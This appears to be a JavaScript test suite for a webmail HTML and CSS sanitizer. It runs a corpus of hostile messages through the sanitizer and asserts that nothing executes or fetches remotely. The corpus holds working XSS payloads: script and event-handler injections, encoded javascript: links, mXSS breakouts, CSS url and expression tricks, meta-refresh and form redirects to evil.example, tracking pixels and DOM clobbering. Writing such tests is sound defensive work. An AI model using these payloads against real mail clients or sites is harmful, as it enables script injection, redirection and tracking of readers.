// Bad-mail corpus for the sanitizer (INBOX_SPEC §4.2 "Tests", Phase 1 done list).
// Each case is checked on the parsed output, not by string matching alone:
// nothing may execute, and nothing remote may be fetchable.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { JSDOM } from 'jsdom';
import { sanitizeMailHtml, cleanCss, PLACEHOLDER_IMAGE, FIT_CSS } from '../src/sanitize.js';

const ORIGIN = 'https://mail.clintgeek.com';
const parse = (html) => new JSDOM(html).window.document;

/** Every attribute value and <style> text in the output document. */
function allValues(doc) {
  const out = [];
  for (const el of doc.querySelectorAll('*')) {
    for (const a of el.attributes) out.push({ el: el.nodeName, name: a.name, value: a.value });
    if (el.nodeName === 'STYLE') out.push({ el: 'STYLE', name: '#text', value: el.textContent });
  }
  return out;
}

/** The invariants every rendered message must hold. */
function assertSafe(html, label) {
  const doc = parse(html);
  const head = doc.head.firstElementChild;
  assert.equal(head?.getAttribute('http-equiv'), 'Content-Security-Policy', `${label}: CSP meta first in head`);
  assert.match(head.getAttribute('content'), /^default-src 'none'; img-src data: https:\/\/mail\.clintgeek\.com\/img\/; style-src 'unsafe-inline'$/);
  // Only our own metas in head, nothing from the mail.
  assert.equal(doc.head.querySelectorAll('*').length, 4, `${label}: head holds only our metas and our style`);
  assert.equal(doc.head.querySelector('style')?.textContent, FIT_CSS, `${label}: the head's style is ours, unchanged`);
  for (const bad of ['script', 'svg', 'math', 'iframe', 'object', 'embed', 'form', 'input', 'button', 'base', 'link', 'frame', 'template', 'noscript']) {
    assert.equal(doc.body.querySelectorAll(bad).length, 0, `${label}: no <${bad}>`);
  }
  assert.equal(doc.body.querySelectorAll('meta').length, 0, `${label}: no meta in body`);
  for (const { el, name, value } of allValues(doc)) {
    if (el === 'META' && doc.head.contains(doc.querySelector(`meta[${name}]`))) continue;
    assert.ok(!/^on/i.test(name), `${label}: no event handler ${name} on ${el}`);
    assert.ok(!/javascript:|vbscript:/i.test(value), `${label}: no script URL in ${el}@${name}`);
    assert.ok(!/url\s*\(|@import|expression\s*\(|-moz-binding|behavior/i.test(value) || name === 'href',
      `${label}: no fetching CSS in ${el}@${name}: ${value}`);
    if (name === 'src') {
      assert.ok(value === PLACEHOLDER_IMAGE || value.startsWith(`${ORIGIN}/img/`) || /^data:image\/(png|jpe?g|gif|webp|avif);base64,/i.test(value),
        `${label}: img src is placeholder, our /img/ or raster data: (${value.slice(0, 60)})`);
    }
    if (['srcset', 'background', 'poster', 'action', 'formaction', 'ping', 'xlink:href'].includes(name)) {
      assert.fail(`${label}: ${name} survived on ${el}`);
    }
  }
  for (const a of doc.body.querySelectorAll('a[href], area[href]')) {
    assert.match(a.getAttribute('href'), /^(https?|mailto|tel):/i, `${label}: link scheme`);
    assert.equal(a.getAttribute('target'), '_blank', `${label}: link opens a new tab`);
    assert.equal(a.getAttribute('rel'), 'noopener noreferrer', `${label}: link rel`);
  }
  for (const el of doc.body.querySelectorAll('[target]')) {
    assert.ok(el.matches('a[href], area[href]'), `${label}: target only on links`);
  }
  return doc;
}

const corpus = [
  ['script tag', '<p>hi</p><script>alert(1)</script>'],
  ['img onerror', '<img src="x" onerror="alert(1)">'],
  ['body onload', '<body onload="alert(1)"><p>x</p></body>'],
  ['inline svg with script', '<svg><script>alert(1)</script><circle r="5"/></svg>'],
  ['svg animate href', '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a></svg>'],
  ['svg use xlink', '<svg><use xlink:href="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=#x"/></svg>'],
  ['mathml', '<math><mi xlink:href="javascript:alert(1)">x</mi></math>'],
  ['javascript link', '<a href="javascript:alert(1)">click</a>'],
  ['javascript link, entity encoded', '<a href="jav&#x61;script:alert(1)">click</a>'],
  ['javascript link, whitespace', '<a href=" javascript:alert(1)">click</a>'],
  ['data: link', '<a href="data:text/html,<script>alert(1)</script>">x</a>'],
  ['vbscript link', '<a href="vbscript:msgbox(1)">x</a>'],
  ['relative link', '<a href="/api/users/me">x</a>'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example/">'],
  ['base href', '<base href="https://evil.example/"><a href="x">x</a>'],
  ['iframe', '<iframe src="https://evil.example/"></iframe>'],
  ['object/embed', '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x">'],
  ['nested forms', '<form action="https://evil.example/"><form><input name="p" type="password"><button formaction="https://evil.example/">go</button></form></form>'],
  ['tracking pixel', '<img src="https://track.example/p.gif?u=chef" width="1" height="1">'],
  ['srcset', '<img src="https://a.example/x.png" srcset="https://a.example/x2.png 2x">'],
  ['background attribute', '<table background="https://track.example/bg.png"><tr><td>x</td></tr></table>'],
  ['css url in style attr', '<div style="background:url(https://track.example/a.png);color:red">x</div>'],
  ['css url escaped', '<div style="background:u\\rl(https://track.example/a.png)">x</div>'],
  ['css image-set', '<div style="background-image:image-set(&quot;https://t.example/a.png&quot; 1x)">x</div>'],
  ['css expression', '<div style="width:expression(alert(1))">x</div>'],
  ['css -moz-binding', '<div style="-moz-binding:url(https://evil.example/x.xml#x)">x</div>'],
  ['style block @import', '<style>@import url(https://evil.example/a.css); p{color:red}</style><p>x</p>'],
  ['style block url', '<style>p{background:url("https://track.example/b.png")} b{color:blue}</style><p>x</p>'],
  ['style block font-face', '<style>@font-face{font-family:x;src:url(https://t.example/f.woff)}</style>'],
  ['style block unparseable', '<style>p{color:red;</style><style>}}}{{{</style><p>x</p>'],
  ['namespaced attribute', '<p xmlns:x="http://www.w3.org/1999/xlink" x:href="javascript:alert(1)">x</p>'],
  ['mxss noscript', '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'],
  ['mxss style in svg', '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">'],
  ['video poster', '<video poster="https://track.example/p.png"><source src="https://t.example/v.mp4"></video>'],
  ['area link', '<map name="m"><area href="javascript:alert(1)" shape="rect" coords="0,0,1,1"></map>'],
  ['a ping', '<a href="https://ok.example/" ping="https://track.example/ping">x</a>'],
  ['link stylesheet', '<link rel="stylesheet" href="https://evil.example/a.css">'],
  ['svg image as img', '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+">'],
  ['html as img data', '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">'],
  ['dom clobbering', '<img name="getElementById"><form id="location"></form><a id="cookie" name="cookie">x</a>'],
];

for (const [label, html] of corpus) {
  test(`corpus: ${label}`, () => {
    const { html: out } = sanitizeMailHtml(html);
    assertSafe(out, label);
  });
}

test('remote images become the placeholder unless rewritten to our /img/ path', () => {
  const seen = [];
  const r1 = sanitizeMailHtml('<img src="https://a.example/x.png"><img src="cid:logo@x">');
  assert.equal(r1.blockedImages, 2);
  assert.equal(r1.remoteImages, 1);
  assert.equal(parse(r1.html).querySelectorAll(`img[src="${PLACEHOLDER_IMAGE}"]`).length, 2);

  const r2 = sanitizeMailHtml('<img src="https://a.example/x.png"><img src="cid:logo@x">', {
    rewriteImage: (url, kind) => { seen.push([url, kind]); return `${ORIGIN}/img/tok-${seen.length}`; },
  });
  assert.deepEqual(seen, [['https://a.example/x.png', 'remote'], ['cid:logo@x', 'cid']]);
  const srcs = [...parse(r2.html).querySelectorAll('img')].map((i) => i.getAttribute('src'));
  assert.deepEqual(srcs, [`${ORIGIN}/img/tok-1`, `${ORIGIN}/img/tok-2`]);
  assert.equal(r2.blockedImages, 0);
});

test('a rewriter that returns a foreign URL is ignored', () => {
  const r = sanitizeMailHtml('<img src="https://a.example/x.png">', { rewriteImage: () => 'https://a.example/x.png' });
  assert.equal(parse(r.html).querySelector('img').getAttribute('src'), PLACEHOLDER_IMAGE);
  const r2 = sanitizeMailHtml('<img src="https://a.example/x.png">', { rewriteImage: () => 'https://mail.clintgeek.com.evil.example/img/x' });
  assert.equal(parse(r2.html).querySelector('img').getAttribute('src'), PLACEHOLDER_IMAGE);
});

test('ordinary mail keeps its look: safe CSS, tables, links', () => {
  const html = '<style>.btn{color:#fff;background-color:#06c;padding:4px}</style>' +
    '<table width="100%"><tr><td style="font-family:Arial;color:#333">Hello <b>Chef</b></td></tr></table>' +
    '<a class="btn" href="https://example.com/x?a=1&amp;b=2">Open</a> <a href="mailto:a@b.c">mail</a>';
  const doc = assertSafe(sanitizeMailHtml(html).html, 'ordinary');
  assert.match(doc.body.querySelector('style').textContent, /background-color:#06c/);
  assert.equal(doc.querySelector('td').getAttribute('style'), 'font-family:Arial;color:#333');
  assert.equal(doc.querySelector('a.btn').getAttribute('href'), 'https://example.com/x?a=1&b=2');
  assert.equal(doc.querySelectorAll('a[target="_blank"]').length, 2);
});

test('link without a safe scheme loses its href and its target', () => {
  const doc = parse(sanitizeMailHtml('<a href="javascript:alert(1)" target="_top">x</a>').html);
  const a = doc.querySelector('a');
  assert.equal(a.hasAttribute('href'), false);
  assert.equal(a.hasAttribute('target'), false);
});

test('mail content cannot come before the CSP meta', () => {
  const out = sanitizeMailHtml('<head><meta http-equiv="Content-Security-Policy" content="default-src *"><title>x</title></head><p>y</p>').html;
  const doc = assertSafe(out, 'head injection');
  assert.equal(doc.querySelectorAll('meta[http-equiv]').length, 1);
});

test('cleanCss drops fetching declarations and keeps the rest', () => {
  assert.equal(cleanCss('color:red;background:url(x.png);margin:0', 'declarationList'), 'color:red;margin:0');
  assert.equal(cleanCss('@import "a.css";p{color:red}', 'stylesheet'), 'p{color:red}');
  assert.equal(cleanCss('p{color:red', 'stylesheet'), 'p{color:red}'); // EOF closes a block (CSS Syntax §5)
  assert.equal(cleanCss('}}}{{{', 'stylesheet'), '');
  assert.equal(cleanCss('<!-- p{color:red} -->', 'stylesheet'), 'p{color:red}');
  assert.equal(cleanCss('@foo{p{background:url(x.png)}} b{color:red}', 'stylesheet'), '@foo{p{}}b{color:red}');
  assert.equal(cleanCss('--x:url(a.png);color:red', 'declarationList'), 'color:red');
  assert.equal(cleanCss('', 'stylesheet'), '');
  // css-tree decodes escapes, so the banned-word check sees the real text.
  assert.equal(cleanCss('content:"\\201C"', 'declarationList'), 'content:"\u201C"');
  assert.equal(cleanCss('background:u\\72 l(x.png);color:red', 'declarationList'), ''); // escaped url(: fails closed
});

test('a hostile style attribute does not break the rest of the document', () => {
  const doc = parse(sanitizeMailHtml('<p style="}}}{{{;;">a</p><p>b</p>').html);
  assert.equal(doc.querySelectorAll('p').length, 2);
  assert.equal(doc.querySelector('p').hasAttribute('style'), false);
});

// Gemmy #3457: css-tree decodes \3c and \3e inside strings, so the decoded
// stylesheet held a literal </style>. Serialized as RAWTEXT, it closed the
// style element and let a <meta refresh> (not blocked by CSP or sandbox)
// steer the reader frame away.
test('a CSS-escaped </style> cannot break out of the style element', () => {
  const evil = String.raw`<style>p{content:"\3c/style\3e<meta http-equiv=refresh content=0;url=https://evil.example><script>alert(1)</script>"}</style><p>hi</p>`;
  const { html } = sanitizeMailHtml(evil, { publicOrigin: ORIGIN });
  const doc = parse(html);
  assert.equal(doc.querySelectorAll('meta[http-equiv="refresh" i]').length, 0);
  assert.equal(doc.querySelectorAll('script').length, 0);
  for (const s of doc.querySelectorAll('style')) assert.doesNotMatch(s.textContent, /</);
  assert.ok(!/evil\.example/.test(html));
});

test('cleanCss never returns a raw < (stylesheet or style attribute)', () => {
  assert.equal(cleanCss(String.raw`p{content:"\3c/style\3e"}`, 'stylesheet'), '');
  assert.doesNotMatch(cleanCss(String.raw`content:"\3c b\3e"; color: red`, 'declarationList'), /</);
});

// H2: a letter wider than the phone's frame. JSDOM lays nothing out, so this
// checks that our rules are there, first, and are only CSS; the look is
// checked in a browser.
test('every letter carries our fit rules ahead of its own styles, and no script or viewport trick', () => {
  const { html } = sanitizeMailHtml('<style>img{max-width:none}</style><table width="600"><tr><td><img src="https://x.example/a.png" width="600" height="200"></td></tr></table>');
  const doc = assertSafe(html, 'fit');
  const styles = [...doc.querySelectorAll('style')];
  assert.equal(styles[0].parentNode, doc.head);
  assert.equal(styles[0].textContent, FIT_CSS);
  assert.match(FIT_CSS, /img,table\{max-width:100%!important\}/);
  assert.match(FIT_CSS, /pre\{white-space:pre-wrap/);
  // A hidden picture's placeholder keeps the size the letter gave it.
  assert.ok(FIT_CSS.includes(`img:not([src="${PLACEHOLDER_IMAGE}"]){height:auto!important}`));
  assert.doesNotMatch(FIT_CSS, /url\s*\(|@import|expression|javascript:/i);
  assert.equal(doc.querySelectorAll('script').length, 0);
});

// ── the letter's own <body>: its look is carried onto a wrapper, nothing else is ──
const wrapOf = (html) => /<body>(<div class="mg-body"[^>]*>)/.exec(sanitizeMailHtml(html).html)?.[1];

test('a letter keeps the ground and the type its body set, by style or by the old attributes', () => {
  assert.equal(wrapOf('<html><body style="font-family:Arial,sans-serif;background:#0b3d2e;color:#fff"><p>hi</p></body></html>'),
    '<div class="mg-body" style="font-family:Arial,sans-serif;background:#0b3d2e;color:#fff">');
  assert.equal(wrapOf('<body bgcolor="#102030" text="white"><p>hi</p></body>'), '<div class="mg-body" style="background-color:#102030;color:white">');
  // No body of its own, or one that says nothing: a plain wrapper.
  assert.equal(wrapOf('<p>hi</p>'), '<div class="mg-body">');
  assert.equal(wrapOf('<body class="x" id="y" onload="alert(1)" data-z="1"><p>hi</p></body>'), '<div class="mg-body">');
});

test('nothing a body says can fetch, run, or break out of the wrapper tag', () => {
  // A style that would fetch loses that declaration and keeps the rest.
  assert.equal(wrapOf('<body style="background:url(https://evil.test/x.png);color:red">x</body>'), '<div class="mg-body" style="color:red">');
  assert.equal(wrapOf('<body style="behavior:url(x.htc)">x</body>'), '<div class="mg-body">');
  // An attribute that is not a plain colour is not carried.
  assert.equal(wrapOf('<body bgcolor="red;background:url(https://evil.test/)">x</body>'), '<div class="mg-body">');
  assert.equal(wrapOf(`<body bgcolor='red" onmouseover="alert(1)'>x</body>`), '<div class="mg-body">');
  // A quote inside a style value stays inside the attribute.
  const out = sanitizeMailHtml(`<body style='font-family:"A\\"><script>alert(1)</script>"'>x</body>`).html;
  assert.doesNotMatch(out, /<script/i);
  const tag = /<body>(<div class="mg-body"[^>]*>)/.exec(out)[1];
  assert.doesNotMatch(tag.replace(/^<div class="mg-body"( style="[^"]*")?>$/, ''), /./, `the tag is the wrapper and nothing more: ${tag}`);
  // And the wrapper is ours alone: a letter cannot pass for it.
  for (const hostile of ['<body style="color:red" onclick="x()">x</body>', '<body background="https://evil.test/t.gif">x</body>']) {
    assert.doesNotMatch(sanitizeMailHtml(hostile).html, /onclick|evil\.test/);
  }
});
